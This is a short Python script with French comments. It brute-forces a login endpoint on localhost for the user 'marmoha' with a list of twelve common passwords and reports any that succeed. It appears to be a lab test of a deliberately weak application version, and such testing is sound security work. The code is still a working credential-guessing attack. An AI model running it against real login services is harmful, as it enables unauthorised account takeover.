#!/usr/bin/env python3
"""Test rapide de brute force sur V1"""
import requests
import json

PASSWORDS = ['123456', 'password', 'admin', '12345678', 'qwerty', 
             '123', 'abc123', 'password123', 'admin123', '1234',
             'pwd123', 'hacker123']

print("🎯 Test Brute Force sur marmoha (V1)")
print("=" * 50)

for i, pwd in enumerate(PASSWORDS, 1):
    try:
        response = requests.post(
            'http://127.0.0.1:8000/login',
            json={'username': 'marmoha', 'password': pwd},
            timeout=2
        )
        data = response.json()
        
        if response.status_code == 200 and data.get('success'):
            print(f"\n🚨 MOT DE PASSE TROUVÉ À LA TENTATIVE {i}!")
            print(f"   🔑 Password: {pwd}")
            print(f"   👤 User: {data.get('username')}")
            print(f"   🆔 ID: {data.get('user_id')}")
            break
        else:
            print(f"❌ Tentative {i}: '{pwd}' → Échec")
            
    except Exception as e:
        print(f"⚠️  Erreur tentative {i}: {e}")
        break
else:
    print("\n❌ Mot de passe non trouvé")
